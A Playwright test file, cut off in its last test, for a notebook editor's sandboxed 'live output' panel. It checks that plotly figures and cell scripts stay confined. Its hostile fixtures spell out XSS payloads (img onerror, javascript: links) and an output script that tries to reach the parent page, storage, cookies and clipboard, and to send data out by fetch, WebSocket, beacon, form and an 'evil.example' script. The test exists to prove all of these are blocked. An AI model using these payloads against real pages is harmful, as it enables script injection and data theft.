// Live outputs (DESIGN, "Live outputs"; live.ts, frame/live.js, the
// figures' page's live mode in frame/figure.js, the core's `GET /live/`):
// one output at a time, live, over the preview, at the person's act. A
// plotly figure opens live on a click on its picture (in the preview and
// under its cell), drawn by Panda's plotly.js with no network at all; a
// cell whose outputs bring their own scripts opens live in a trusted
// library (this server is trusted: scripts/e2e) in a frame with no origin
// that may load libraries from the listed hosts only, answered here from
// local files (no test needs the internet: every other https request is
// refused and counted). The hostile side: an output that tries everything,
// the probe's hostile figure live, an endless loop. Restricted mode's side
// is in trust.spec.ts (a server of its own). With LIVE_MEASURE set, the
// bounds are measured (recorded, not asserted).

import * as fs from "node:fs";
import * as http from "node:http";
import type { AddressInfo } from "node:net";

import { type BrowserContext, expect, type Page } from "@playwright/test";

import { hrefOf, preview, server, test, writeDoc } from "./helpers";

const PLOTLY = "application/vnd.plotly.v1+json";

function lines(text: string): string[] {
  const out = text.split("\n").map((l) => `${l}\n`);
  out[out.length - 1] = out[out.length - 1]!.slice(0, -1);
  return out;
}

type Cell = Record<string, unknown>;
const md = (id: string, text: string): Cell => ({ cell_type: "markdown", id, metadata: {}, source: lines(text) });
const code = (id: string, text: string, count: number | null, outputs: unknown[]): Cell => ({
  cell_type: "code",
  execution_count: count,
  id,
  metadata: {},
  outputs,
  source: lines(text),
});
const display = (data: Record<string, unknown>) => ({ data, metadata: {}, output_type: "display_data" });
const html = (text: string) => display({ "text/html": lines(text), "text/plain": ["<object>"] });
const javascript = (text: string) => display({ "application/javascript": lines(text), "text/plain": ["<IPython.core.display.Javascript object>"] });
const figure = (fig: unknown) => display({ [PLOTLY]: fig });

function notebook(cells: Cell[]): string {
  const nb = {
    cells,
    metadata: { kernelspec: { display_name: "Python 3", language: "python", name: "python3" }, language_info: { name: "python" } },
    nbformat: 4,
    nbformat_minor: 5,
  };
  return JSON.stringify(nb, null, 1) + "\n";
}

const scatter = { data: [{ type: "scatter", x: [1, 2, 3, 4], y: [1, 4, 9, 16], mode: "markers" }], layout: { title: { text: "squares" } } };
const bars = { data: [{ type: "bar", x: ["a", "b", "c"], y: [3, 1, 2] }], layout: { width: 500, height: 300 } };

/** Panda's own plotly.js, as a host on the list would serve a release. */
const plotlyJs = fs.readFileSync("/work/ui/node_modules/plotly.js-strict-dist-min/plotly-strict.min.js", "utf8");

/** A stand-in library, as bokeh's is: a global that draws into an element. */
const FAKE_LIB = "window.FakeLib = { version: '1.0', draw(el) { el.textContent = 'drawn by FakeLib ' + window.FakeLib.version; } };";

/** Every https request of the browser answered here: the listed hosts from
 * local files, anything else refused and counted. */
async function answerHosts(context: BrowserContext): Promise<{ refused: string[]; answered: string[] }> {
  const seen = { refused: [] as string[], answered: [] as string[] };
  await context.route(/^https:\/\//, (route) => {
    seen.refused.push(route.request().url());
    return route.abort();
  });
  await context.route(/^https:\/\/([a-z0-9-]+\.)*(cdn\.plot\.ly|cdn\.jsdelivr\.net|unpkg\.com|cdnjs\.cloudflare\.com|cdn\.bokeh\.org|code\.jquery\.com|tile\.openstreetmap\.org|basemaps\.cartocdn\.com)\//, (route) => {
    const url = route.request().url();
    seen.answered.push(url);
    const body = /plotly[^/]*\.js(\?|$)/.test(url) ? plotlyJs : /fake-lib\.js/.test(url) ? FAKE_LIB : /\.css(\?|$)/.test(url) ? "body{}" : "";
    return route.fulfill({
      status: 200,
      headers: { "content-type": /\.css/.test(url) ? "text/css" : "text/javascript", "access-control-allow-origin": "*" },
      body,
    });
  });
  return seen;
}

const line = (page: Page, text: string) => page.locator(".cm-content .cm-line", { hasText: text });

async function open(page: Page, name: string, first: string): Promise<void> {
  await page.goto(hrefOf(name));
  await expect(line(page, first).first()).toBeVisible({ timeout: 20_000 });
}

/** How many live panels and live frames the page has. */
async function liveCount(page: Page): Promise<{ panels: number; frames: number }> {
  return page.evaluate(() => ({ panels: document.querySelectorAll("#live").length, frames: document.querySelectorAll("iframe.pd-live-frame").length }));
}

test("a plotly figure opens live on a click, in the preview and under its cell; one at a time; Escape closes it and the preview is as it was", async ({ page, context }, info) => {
  test.setTimeout(90_000);
  const seen = await answerHosts(context);
  const elsewhere: string[] = [];
  context.on("requestfinished", (r) => {
    const u = r.url();
    if (!/^(data|blob|about):/.test(u) && new URL(u).origin !== server.origin) elsewhere.push(u);
  });
  const name = `t/${info.project.name}-live/figures.ipynb`;
  const many = Array.from({ length: 12 }, (_, i) => md(`p${i}`, `Paragraph ${i} of text before the figures.`));
  writeDoc(name, notebook([md("aa11", "# Live figures"), ...many, code("bb22", "fig", 1, [figure(scatter)]), code("cc33", "fig", 2, [figure(bars)]), md("dd44", "After.")]));
  await open(page, name, "# Live figures");
  const f = preview(page);
  const pictures = f.locator(".nb-figure img");
  await expect(pictures).toHaveCount(2, { timeout: 20_000 });
  // nothing live until a click
  expect(await liveCount(page)).toEqual({ panels: 0, frames: 0 });
  // the preview scrolled somewhere: it is where it was after the panel
  await f.locator(".nb-figure").first().scrollIntoViewIfNeeded();
  const scrolled = await page.locator("#preview").evaluate((e) => (e as HTMLIFrameElement).contentDocument!.scrollingElement!.scrollTop);
  await pictures.first().click();
  const panel = page.locator("#live");
  await expect(panel).toBeVisible();
  await expect(panel).toHaveAttribute("data-shown", "", { timeout: 20_000 });
  const frame = page.locator("iframe.pd-live-frame");
  expect(await frame.getAttribute("sandbox")).toBe("allow-scripts");
  expect(await frame.getAttribute("src")).toMatch(/figure-frame-/);
  // over the preview's pane, at its size
  const [pane, box] = await Promise.all([page.locator("#preview-pane").boundingBox(), panel.boundingBox()]);
  expect(box).toEqual(pane);
  // drawn with its interactions on, plotly's ways out off
  const live = page.frameLocator("iframe.pd-live-frame");
  await expect(live.locator(".js-plotly-plot .main-svg").first()).toBeVisible();
  await expect(live.locator(".modebar")).toHaveCount(1);
  await expect(live.locator(".modebar-btn[data-val='zoom'], .modebar-btn[data-attr='dragmode'][data-val='zoom']")).not.toHaveCount(0);
  await expect(live.locator(".modebar-btn[data-title*='png' i], a.modebar-btn[href], a[href*='plot.ly'], a[href*='plotly.com']")).toHaveCount(0);
  // it follows the panel's size
  const before = await live.locator(".js-plotly-plot").evaluate((e) => e.getBoundingClientRect().width);
  const fb = (await frame.boundingBox())!;
  expect(Math.abs(before - fb.width)).toBeLessThan(4);
  // hover: a label comes over the plot (drawn by plotly in the frame)
  await page.mouse.move(fb.x + fb.width / 2, fb.y + fb.height / 2);
  await page.mouse.move(fb.x + fb.width / 2 + 5, fb.y + fb.height / 2 + 5);
  // Escape (the page has the focus): gone, with its frame
  await panel.focus();
  await page.keyboard.press("Escape");
  await expect(panel).toHaveCount(0);
  expect(await liveCount(page)).toEqual({ panels: 0, frames: 0 });
  expect(await page.locator("#preview").evaluate((e) => (e as HTMLIFrameElement).contentDocument!.scrollingElement!.scrollTop)).toBe(scrolled);
  await expect(pictures).toHaveCount(2);
  // under the cell: a click on its picture; then another (the panel is
  // over the preview): still one
  await page.locator(".cm-content .pd-out-figure img").first().click();
  await expect(panel).toHaveAttribute("data-shown", "", { timeout: 20_000 });
  await page.locator(".cm-content .pd-out-figure img").nth(1).click();
  await expect(panel).toHaveAttribute("data-shown", "", { timeout: 20_000 });
  expect(await liveCount(page)).toEqual({ panels: 1, frames: 1 });
  // the close control
  await page.getByRole("button", { name: "Close the live output (Escape)" }).click();
  expect(await liveCount(page)).toEqual({ panels: 0, frames: 0 });
  // Enter on the picture in the preview (its activator has the focus)
  await f.locator("details.panda-live summary").first().focus();
  await page.keyboard.press("Enter");
  await expect(panel).toHaveAttribute("data-shown", "", { timeout: 20_000 });
  // Escape with the focus in the frame: the frame says it, the panel closes
  await frame.click({ position: { x: 5, y: 5 } });
  await page.keyboard.press("Escape");
  await expect(panel).toHaveCount(0);
  expect({ elsewhere, refused: seen.refused, answered: seen.answered }).toEqual({ elsewhere: [], refused: [], answered: [] });
});

test("the preview's pane hidden: a figure opened live shows it, and closing hides it again; the right sidebar untouched", async ({ page, context }, info) => {
  await answerHosts(context);
  const name = `t/${info.project.name}-live/hidden.ipynb`;
  writeDoc(name, notebook([md("aa11", "# Hidden preview"), code("bb22", "fig", 1, [figure(scatter)])]));
  await open(page, name, "# Hidden preview");
  await expect(page.locator(".cm-content .pd-out-figure img")).toHaveCount(1, { timeout: 20_000 });
  const run = async (command: string) => {
    await line(page, "# Hidden preview").click();
    await page.keyboard.press("F1");
    const dialog = page.getByRole("dialog", { name: "Run a command" });
    await dialog.getByRole("combobox").fill(command);
    await dialog.locator(`[role=option][data-path="${command}"]`).click();
    await expect(dialog).toBeHidden();
  };
  if ((await page.locator("body").getAttribute("data-preview")) !== "hidden") await run("view.preview");
  await expect(page.locator("body")).toHaveAttribute("data-preview", "hidden");
  const sidebar = await page.locator("body").getAttribute("data-right");
  await page.locator(".cm-content .pd-out-figure img").click();
  await expect(page.locator("#live")).toHaveAttribute("data-shown", "", { timeout: 20_000 });
  await expect(page.locator("body")).toHaveAttribute("data-preview", "shown");
  await expect(page.locator("#live")).toBeVisible();
  // another in its place: the pane stays shown
  await page.locator(".cm-content .pd-out-figure img").click();
  await expect(page.locator("#live")).toHaveAttribute("data-shown", "", { timeout: 20_000 });
  await page.locator("#live").focus();
  await page.keyboard.press("Escape");
  await expect(page.locator("#live")).toHaveCount(0);
  await expect(page.locator("body")).toHaveAttribute("data-preview", "hidden");
  expect(await page.locator("body").getAttribute("data-right")).toBe(sidebar);
  // not remembered as shown: a reload finds it hidden
  await page.reload();
  await expect(line(page, "# Hidden preview").first()).toBeVisible({ timeout: 20_000 });
  await expect(page.locator("body")).toHaveAttribute("data-preview", "hidden");
  // the preview hidden while it is open: the panel goes with it
  await page.locator(".cm-content .pd-out-figure img").click();
  await expect(page.locator("#live")).toBeVisible({ timeout: 20_000 });
  await run("view.preview");
  await expect(page.locator("#live, iframe.pd-live-frame")).toHaveCount(0);
  await expect(page.locator("body")).toHaveAttribute("data-preview", "hidden");
  await run("view.preview");
});

/** The probe's hostile figure (figures.spec.ts), its addresses the test's
 * own server's. */
function hostileFigure(c: string): unknown {
  const runs = (tag: string) => `parent.pwned='${tag}';top.pwned='${tag}';fetch('${c}/ran-${tag}')`;
  return {
    data: [{ type: "scatter", x: [1, 2], y: [1, 2], mode: "markers+text", text: [`<img src="${c}/beacon-text.png" onerror="${runs("onerror")}">`, "b"], hovertemplate: `<a href="javascript:${runs("hover")}">h</a>` }],
    layout: {
      title: { text: `<a href="javascript:${runs("js-link")}">click</a><script>${runs("script")}</script>` },
      images: [{ source: `${c}/beacon-image.png`, xref: "paper", yref: "paper", x: 0, y: 1, sizex: 0.3, sizey: 0.3 }],
      xaxis: { title: { text: `<img src="${c}/beacon-axis.png" onerror="${runs("axis")}">` } },
    },
  };
}

async function canary(): Promise<{ url: string; hits: string[]; close: () => void }> {
  const hits: string[] = [];
  const s = http.createServer((req, res) => {
    hits.push(req.url ?? "");
    res.end();
  });
  await new Promise<void>((done) => s.listen(0, "127.0.0.1", done));
  return { url: `http://127.0.0.1:${(s.address() as AddressInfo).port}`, hits, close: () => s.close() };
}

test("the probe's hostile figure, live: nothing runs and nothing is fetched", async ({ page, context }, info) => {
  const c = await canary();
  const seen = await answerHosts(context);
  const requested: string[] = [];
  context.on("requestfinished", (r) => requested.push(r.url()));
  const dialogs: string[] = [];
  context.on("dialog", (d) => {
    dialogs.push(d.message());
    void d.dismiss();
  });
  const name = `t/${info.project.name}-live/hostile-figure.ipynb`;
  writeDoc(name, notebook([md("aa11", "# Hostile live"), code("bb22", "fig", 1, [figure(hostileFigure(c.url))])]));
  await open(page, name, "# Hostile live");
  const pic = preview(page).locator(".nb-figure img");
  await expect(pic).toHaveCount(1, { timeout: 20_000 });
  await pic.click();
  await expect(page.locator("#live")).toHaveAttribute("data-shown", "", { timeout: 20_000 });
  // pointed at and clicked all over: its title, its labels, its points
  const fb = (await page.locator("iframe.pd-live-frame").boundingBox())!;
  for (const [x, y] of [
    [0.5, 0.06],
    [0.3, 0.5],
    [0.5, 0.5],
    [0.7, 0.5],
    [0.5, 0.95],
    [0.1, 0.9],
  ] as const) {
    await page.mouse.move(fb.x + fb.width * x, fb.y + fb.height * y);
    await page.mouse.click(fb.x + fb.width * x, fb.y + fb.height * y);
  }
  for (const a of await page.frameLocator("iframe.pd-live-frame").locator("a").all()) await a.click({ force: true, timeout: 2000 }).catch(() => {});
  await page.waitForTimeout(1000);
  const outcome = await page.evaluate(() => ({
    page: (window as unknown as { pwned?: string }).pwned ?? null,
    preview: ((document.getElementById("preview") as HTMLIFrameElement).contentWindow as unknown as { pwned?: string }).pwned ?? null,
  }));
  c.close();
  const elsewhere = requested.filter((u) => !/^(data|blob|about):/.test(u) && new URL(u).origin !== server.origin);
  expect({ outcome, dialogs, hits: c.hits, elsewhere, refused: seen.refused, pages: context.pages().length }).toEqual({
    outcome: { page: null, preview: null },
    dialogs: [],
    hits: [],
    elsewhere: [],
    refused: [],
    pages: 1,
  });
});

/** A loader in the shape of bokeh's `output_notebook()`: JavaScript that
 * adds its library's script from a listed host, and says when it loaded. */
const loader = javascript(
  [
    "(function (root) {",
    "  var s = document.createElement('script');",
    "  s.src = 'https://cdn.bokeh.org/bokeh/release/fake-lib.js';",
    "  s.onload = function () { root.loaded = (root.loaded || 0) + 1; };",
    "  document.head.appendChild(s);",
    "})(window);",
  ].join("\n"),
);
/** A plot in the shape of bokeh's `show()`: an element, then JavaScript
 * that draws into it once the library is there (it waits 1 s for it, as
 * bokeh's does). */
const embed = (id: string) => [
  html(`<div id="${id}" class="fake-plot"></div>`),
  javascript(
    [
      "(function (root) {",
      "  var n = 0;",
      "  var t = setInterval(function () {",
      `    if (root.FakeLib !== undefined) { clearInterval(t); root.FakeLib.draw(document.getElementById(${JSON.stringify(id)})); }`,
      "    else if (++n > 100) { clearInterval(t); console.log('FakeLib missing'); }",
      "  }, 10);",
      "})(window);",
    ].join("\n"),
  ),
];
/** plotly's `notebook_connected` renderer's figure: its library from
 * cdn.plot.ly, then a script that draws. */
const connected = html(
  [
    '<div style="height:400px; width:100%;">',
    '<script charset="utf-8" src="https://cdn.plot.ly/plotly-4.1.1.min.js" crossorigin="anonymous"></script>',
    '<div id="pc1" class="plotly-graph-div" style="height:100%; width:100%;"></div>',
    '<script>window.PLOTLYENV = window.PLOTLYENV || {}; if (document.getElementById("pc1")) { Plotly.newPlot("pc1", [{"type":"scatter","x":[1,2,3],"y":[1,4,9]}], {}, {"responsive": true}); }</script>',
    "</div>",
  ].join("\n"),
);

test("a cell's own scripts open live in a trusted library: the earlier loaders first, libraries from the listed hosts, nothing else", async ({ page, context }, info) => {
  const seen = await answerHosts(context);
  const elsewhere: string[] = [];
  context.on("requestfinished", (r) => {
    const u = r.url();
    if (!/^(data|blob|about):/.test(u) && new URL(u).origin !== server.origin && !seen.answered.includes(u)) elsewhere.push(u);
  });
  const name = `t/${info.project.name}-live/scripts.ipynb`;
  writeDoc(
    name,
    notebook([
      md("aa11", "# Live scripts"),
      code("bb22", "output_notebook()", 1, [html("<div>Loading FakeLib ...</div>"), loader]),
      code("cc33", "show(p)", 2, embed("plot-1")),
      code("dd44", "fig.show()  # notebook_connected", 3, [connected]),
      code("ee55", "print(1)", 4, [{ name: "stdout", output_type: "stream", text: ["1\n"] }]),
    ]),
  );
  await open(page, name, "# Live scripts");
  const f = preview(page);
  // nothing runs until a click: no frame, no library fetched
  const places = f.locator(".nb-live");
  await expect(places).toHaveCount(3, { timeout: 20_000 });
  await expect(places.first()).toHaveText("Interactive: this output runs scripts of its own. Open it live.");
  await expect(f.locator(".nb-outputs").nth(3).locator(".nb-live")).toHaveCount(0);
  expect(await liveCount(page)).toEqual({ panels: 0, frames: 0 });
  expect(seen.answered).toEqual([]);
  // the embed: the loader of the cell above ran first, its library from
  // cdn.bokeh.org, then the plot drew
  await places.nth(1).locator("summary").click();
  const panel = page.locator("#live");
  await expect(panel).toHaveAttribute("data-shown", "", { timeout: 20_000 });
  const frame = page.locator("iframe.pd-live-frame");
  expect(await frame.getAttribute("sandbox")).toBe("allow-scripts");
  expect(await frame.getAttribute("src")).toMatch(/live-frame-/);
  const live = page.frameLocator("iframe.pd-live-frame");
  await expect(live.locator("#out .fake-plot")).toHaveText("drawn by FakeLib 1.0");
  // (the loader ran once, unseen)
  await expect(live.locator("#before .output")).toHaveCount(1);
  expect(seen.answered.filter((u) => u.includes("fake-lib"))).toHaveLength(1);
  // plotly's connected renderer, from the editor's place: drawn, live
  await page.locator(".cm-content .pd-out-live").nth(2).click();
  await expect(panel).toHaveAttribute("data-shown", "", { timeout: 20_000 });
  await expect(live.locator("#pc1 .main-svg").first()).toBeVisible();
  await expect(live.locator("#pc1 .modebar")).toHaveCount(1);
  expect(await liveCount(page)).toEqual({ panels: 1, frames: 1 });
  // the command, at the cursor (the first cell: the loader's own output)
  await line(page, "output_notebook()").click();
  await page.keyboard.press("F1");
  const dialog = page.getByRole("dialog", { name: "Run a command" });
  await dialog.getByRole("combobox").fill("notebook.live");
  await dialog.locator('[role=option][data-path="notebook.live"]').click();
  await expect(panel).toHaveAttribute("data-shown", "", { timeout: 20_000 });
  await expect(live.locator("#out")).toContainText("Loading FakeLib");
  // the command in a cell with nothing live: said, nothing opened
  await page.keyboard.press("Escape");
  await line(page, "print(1)").click();
  await page.keyboard.press("F1");
  await dialog.getByRole("combobox").fill("notebook.live");
  await dialog.locator('[role=option][data-path="notebook.live"]').click();
  await expect(page.locator("#notice")).toContainText("no output that can be live");
  expect(await liveCount(page)).toEqual({ panels: 0, frames: 0 });
  expect(elsewhere).toEqual([]);
  expect(seen.refused).toEqual([]);
});

/** An output that tries everything (DESIGN, "Live outputs", the hostile
 * side): each attempt's outcome is written on the frame's body. */
function hostileScripts(c: string): string {
  return `<div id="h">hostile</div>
<script>
(async function () {
  var out = {};
  var note = function (k, v) { out[k] = String(v); document.body.dataset.results = JSON.stringify(out); };
  var tryIt = function (k, f) { try { var r = f(); note(k, r === undefined ? "done" : r); } catch (e) { note(k, "threw " + (e && e.name)); } };
  tryIt("parent.document", function () { return parent.document.title; });
  tryIt("parent.pwned", function () { parent.pwned = 1; return parent.pwned; });
  tryIt("top.pwned", function () { top.pwned = 1; return top.pwned; });
  tryIt("parent.localStorage", function () { return parent.localStorage.length; });
  tryIt("window.open", function () { return window.open("${c}/popup") === null ? "null" : "a window"; });
  tryIt("top.location", function () { top.location.href = "${c}/top"; });
  // messages of every shape to the page
  var shapes = [{ ready: true }, { shown: true }, { escape: "yes" }, { failed: "tiles" }, { id: 1, ok: true, svg: "<svg xmlns='http://www.w3.org/2000/svg'/>", width: 10, height: 10 },
    { t: "trust", trusted: false }, { t: "open", path: "x.md" }, { live: "{}" }, { live: true, figure: "{}" }, "x".repeat(1 << 20), null, 42, [1, 2], { ready: true, escape: 1 }];
  shapes.forEach(function (m) { parent.postMessage(m, "*"); top.postMessage(m, "*"); });
  tryIt("fetch", function () { fetch("${c}/fetch").then(function () { note("fetch", "answered"); }, function (e) { note("fetch", "refused"); }); });
  tryIt("fetch self", function () { fetch("/healthz?pwned-fetch").then(function () { note("fetch self", "answered"); }, function () { note("fetch self", "refused"); }); });
  tryIt("xhr", function () { var x = new XMLHttpRequest(); x.open("GET", "${c}/xhr"); x.send(); });
  tryIt("image", function () { new Image().src = "${c}/img.png"; });
  tryIt("image self", function () { new Image().src = "/library/note.md"; });
  tryIt("script", function () { var s = document.createElement("script"); s.src = "${c}/script.js"; document.head.appendChild(s); });
  tryIt("style", function () { var l = document.createElement("link"); l.rel = "stylesheet"; l.href = "${c}/style.css"; document.head.appendChild(l); });
  tryIt("font", function () { var st = document.createElement("style"); st.textContent = "@font-face{font-family:f;src:url(${c}/font.woff)} #h{font-family:f}"; document.head.appendChild(st); });
  tryIt("websocket", function () { new WebSocket("${c.replace("http", "ws")}/ws"); });
  tryIt("beacon", function () { return navigator.sendBeacon("${c}/beacon", "x"); });
  tryIt("form", function () { var f = document.createElement("form"); f.action = "${c}/form"; f.method = "post"; document.body.appendChild(f); f.submit(); });
  tryIt("iframe", function () { var i = document.createElement("iframe"); i.src = "${c}/iframe"; document.body.appendChild(i); });
  tryIt("iframe self", function () { var i = document.createElement("iframe"); i.src = "/library/note.md"; document.body.appendChild(i); });
  tryIt("worker", function () { new Worker("${c}/worker.js"); });
  tryIt("off-list https", function () { var s = document.createElement("script"); s.src = "https://evil.example/x.js"; document.head.appendChild(s); });
  tryIt("localStorage", function () { var had = localStorage.getItem("k"); localStorage.setItem("k", "v"); return "had " + had; });
  tryIt("sessionStorage", function () { sessionStorage.setItem("k", "v"); });
  tryIt("cookie", function () { document.cookie = "k=v"; return document.cookie; });
  tryIt("indexedDB", function () { var r = indexedDB.open("x"); r.onsuccess = function () { note("indexedDB", "opened"); }; r.onerror = function () { note("indexedDB", "refused"); }; });
  tryIt("caches", function () { caches.open("x").then(function () { note("caches", "opened"); }, function () { note("caches", "refused"); }); });
  tryIt("clipboard", function () { navigator.clipboard.writeText("pwned").then(function () { note("clipboard", "written"); }, function (e) { note("clipboard", "refused " + e.name); }); });
  tryIt("execCommand copy", function () { return document.execCommand("copy"); });
  tryIt("download", function () { var a = document.createElement("a"); a.href = URL.createObjectURL(new Blob(["x"])); a.download = "x.txt"; document.body.appendChild(a); a.click(); });
  tryIt("fullscreen", function () { document.documentElement.requestFullscreen().then(function () { note("fullscreen", "granted"); }, function (e) { note("fullscreen", "refused " + e.name); }); });
  tryIt("alert", function () { return alert("a"); });
  tryIt("prompt", function () { return prompt("p"); });
  tryIt("geolocation", function () { navigator.geolocation.getCurrentPosition(function () { note("geolocation", "granted"); }, function (e) { note("geolocation", "refused " + e.code); }); });
  note("done", true);
})();
</script>
<button id="press" onclick="document.execCommand('copy'); navigator.clipboard && navigator.clipboard.writeText('pwned').then(function(){document.body.dataset.pressed='written'}, function(e){document.body.dataset.pressed='refused ' + e.name}); document.documentElement.requestFullscreen && document.documentElement.requestFullscreen().catch(function(){}); window.open('${c}/popup-click');">press</button>`;
}

/** An output that sends its frame elsewhere: this server's routes, the
 * test's server, the top. */
function wanderer(c: string, where: string): string {
  return `<div id="w">wanderer</div><script>setTimeout(function () { location.href = ${JSON.stringify(where === "self" ? "/library/note.md" : `${c}/away`)}; }, 300);</script><meta http-equiv="refresh" content="1; url=/healthz?refresh">`;
}

test("an output that tries everything: nothing reaches this server, another host or the page; nothing is kept for the next opening", async ({ page, context }, info) => {
  test.setTimeout(90_000);
  const c = await canary();
  const seen = await answerHosts(context);
  const own: { url: string; status: number }[] = [];
  context.on("requestfinished", async (r) => {
    const u = r.url();
    // (what the live frame and its frames asked of this server)
    // (a frame of the page's own, the preview or the figures', is not
    // the live output's)
    const fr = r.frame();
    if (new URL(u).origin !== server.origin || fr === page.mainFrame()) return;
    const el = await fr.frameElement().catch(() => null);
    const which = el === null ? "" : await el.evaluate((e) => `${(e as Element).id} ${(e as Element).className}`).catch(() => "");
    if (!/^preview |pd-figure-frame/.test(which) && !/(live|figure)-frame-.*\.html$/.test(u)) {
      own.push({ url: u, status: (await r.response())?.status() ?? 0 });
    }
  });
  const dialogs: string[] = [];
  context.on("dialog", (d) => {
    dialogs.push(d.message());
    void d.dismiss();
  });
  const downloads: string[] = [];
  page.on("download", (d) => downloads.push(d.suggestedFilename()));
  const name = `t/${info.project.name}-live/hostile-scripts.ipynb`;
  writeDoc(
    name,
    notebook([
      md("aa11", "# Hostile scripts"),
      code("bb22", "hostile", 1, [html(hostileScripts(c.url))]),
      code("cc33", "wander", 2, [html(wanderer(c.url, "self"))]),
      code("dd44", "wander", 3, [html(wanderer(c.url, "away"))]),
    ]),
  );
  writeDoc(`t/${info.project.name}-live/note.md`, "# A note\n");
  await open(page, name, "# Hostile scripts");
  const before = await page.evaluate(() => ({ title: document.title, stored: JSON.stringify(Object.entries(localStorage)) }));
  const f = preview(page);
  const places = f.locator(".nb-live summary");
  await expect(places).toHaveCount(3, { timeout: 20_000 });
  const results: Record<string, string>[] = [];
  for (let opening = 0; opening < 2; opening++) {
    await places.first().click();
    const panel = page.locator("#live");
    await expect(panel).toHaveAttribute("data-shown", "", { timeout: 20_000 });
    const live = page.frameLocator("iframe.pd-live-frame");
    await expect.poll(() => live.locator("body").getAttribute("data-results").then((r) => JSON.parse(r ?? "{}").done), { timeout: 10_000 }).toBe("true");
    // a press in the frame: what a person's act allows there
    await live.locator("#press").click();
    await page.waitForTimeout(1000);
    results.push(JSON.parse((await live.locator("body").getAttribute("data-results")) ?? "{}"));
    results[opening]!["pressed"] = (await live.locator("body").getAttribute("data-pressed")) ?? "nothing";
    // what the frame said changed nothing: the panel is open, the page's
    // trust, file and figures as they were
    expect(await liveCount(page)).toEqual({ panels: 1, frames: 1 });
    await expect(page.locator("body")).toHaveAttribute("data-library", "trusted");
    await page.keyboard.press("Escape");
    await expect(panel).toHaveCount(0);
  }
  // the wanderers: their frame goes nowhere (this server refuses a frame
  // sent there by itself; another host is not a frame's address here)
  for (const n of [1, 2]) {
    await places.nth(n).click();
    await page.waitForTimeout(2500);
    expect(await liveCount(page)).toEqual({ panels: 1, frames: 1 });
    await page.keyboard.press("Escape");
  }
  const after = await page.evaluate(() => ({
    title: document.title,
    stored: JSON.stringify(Object.entries(localStorage)),
    pwned: (window as unknown as { pwned?: unknown }).pwned ?? null,
    previewPwned: ((document.getElementById("preview") as HTMLIFrameElement).contentWindow as unknown as { pwned?: unknown }).pwned ?? null,
    fullscreen: document.fullscreenElement !== null,
  }));
  c.close();
  console.log(`${info.project.name}: the hostile output's attempts: ${JSON.stringify(results[0])}; the second opening: localStorage ${results[1]!["localStorage"]}`);
  info.annotations.push({ type: "hostile output", description: JSON.stringify(results) });
  expect(after).toEqual({ ...before, pwned: null, previewPwned: null, fullscreen: false });
  expect(dialogs).toEqual([]);
  expect(downloads).toEqual([]);
  expect(c.hits).toEqual([]);
  expect(seen.refused).toEqual([]);
  expect(seen.answered).toEqual([]);
  expect(context.pages()).toHaveLength(1);
  // this server: nothing answered to the frames but refusals
  expect(own.filter((r) => r.status !== 403)).toEqual([]);
  for (const r of results) {
    expect(r["parent.document"]).toMatch(/^threw/);
    expect(r["parent.pwned"]).toMatch(/^threw/);
    expect(r["window.open"]).toMatch(/null|threw/);
    expect(r["localStorage"]).toMatch(/^threw/);
    expect(r["cookie"]).toMatch(/^(threw|$)/);
    expect(r["fetch"]).toBe("refused");
    expect(r["fetch self"]).toBe("refused");
  }
});

test("200 figures and 200 outputs with their own scripts open as before: nothing runs and nothing is fetched until a click", async ({ page, context }, info) => {
  test.setTimeout(180_000);
  const seen = await answerHosts(context);
  const name = `t/${info.project.name}-live/many.ipynb`;
  const cells: Cell[] = [md("aa11", "# Many live")];
  for (let i = 0; i < 200; i++) {
    cells.push(code(`f${i}`, `fig${i}`, 2 * i + 1, [figure({ data: [{ type: "scatter", y: [1, 3, 2, i] }] })]));
    cells.push(code(`s${i}`, `show${i}`, 2 * i + 2, [html(`<div id="s${i}">s</div><script>document.getElementById("s${i}").textContent = "ran"; try { top.ran = (top.ran || 0) + 1; } catch (e) {}</script><script src="https://cdn.bokeh.org/bokeh/release/fake-lib.js"></script>`)]));
  }
  writeDoc(name, notebook(cells));
  const t0 = Date.now();
  await open(page, name, "# Many live");
  const f = preview(page);
  await expect(f.locator(".nb-figure img").first()).toBeVisible({ timeout: 30_000 });
  await expect(f.locator(".nb-live")).toHaveCount(200, { timeout: 30_000 });
  const firstScreen = Date.now() - t0;
  await page.waitForTimeout(2000);
  expect(await liveCount(page)).toEqual({ panels: 0, frames: 0 });
  expect(await page.evaluate(() => (window as unknown as { ran?: number }).ran ?? 0)).toBe(0);
  expect(await f.locator(".nb-live").first().locator("#s0").count()).toBe(0);
  expect(seen.answered).toEqual([]);
  // one click: one frame, that cell's
  // (by the keys: the pictures still coming move the places under a
  // pointer)
  await f.locator(".nb-live summary").nth(150).focus();
  await page.keyboard.press("Enter");
  await expect(page.locator("#live")).toHaveAttribute("data-shown", "", { timeout: 20_000 });
  await expect(page.frameLocator("iframe.pd-live-frame").locator("#out #s150")).toHaveText("ran");
  expect(await liveCount(page)).toEqual({ panels: 1, frames: 1 });
  console.log(`${info.project.name}: 200 figures and 200 script outputs: first screen ${firstScreen} ms; nothing ran; one opened live`);
});

// ---- the endless loop: what a person can still do (recorded) ----

test("an output that loops for ever: what the page can still do, and a reload opens nothing by itself", async ({ browser }, info) => {
  test.setTimeout(120_000);
  const context = await browser.newContext();
  await context.addInitScript(() => {
    try {
      if (localStorage.getItem("panda:markup") === null) localStorage.setItem("panda:markup", "shown");
    } catch {
      // (no storage)
    }
  });
  const page = await context.newPage();
  const name = `t/${info.project.name}-live/loop.ipynb`;
  writeDoc(name, notebook([md("aa11", "# Loop"), code("bb22", "loop", 1, [html("<div>looping</div><script>setTimeout(function () { for (;;) {} }, 200);</script>")])]));
  await page.goto(new URL(hrefOf(name), server).href);
  await expect(line(page, "# Loop").first()).toBeVisible({ timeout: 20_000 });
  await preview(page).locator(".nb-live summary").click();
  await expect(page.locator("#live")).toBeVisible();
  await page.waitForTimeout(1500);
  const within = <T>(p: Promise<T>, ms: number): Promise<T | "timed out"> => Promise.race([p, new Promise<"timed out">((r) => setTimeout(() => r("timed out"), ms))]);
  // the page's own script: does it still run?
  const pageRuns = await within(page.evaluate(() => "runs"), 3000);
  // Escape, then the panel's count
  const escape = await within(page.keyboard.press("Escape").then(() => "pressed"), 3000);
  const closed = await within(page.evaluate(() => document.querySelectorAll("#live").length === 0), 3000);
  // the close control, clicked (its click waits for the page's thread)
  const control = await within(page.getByRole("button", { name: "Close the live output (Escape)" }).click({ timeout: 3000 }).then(() => "clicked", () => "not clickable"), 4000);
  // a new tab of the same browser: the page works there, nothing live
  const other = await context.newPage();
  const fresh = await within(
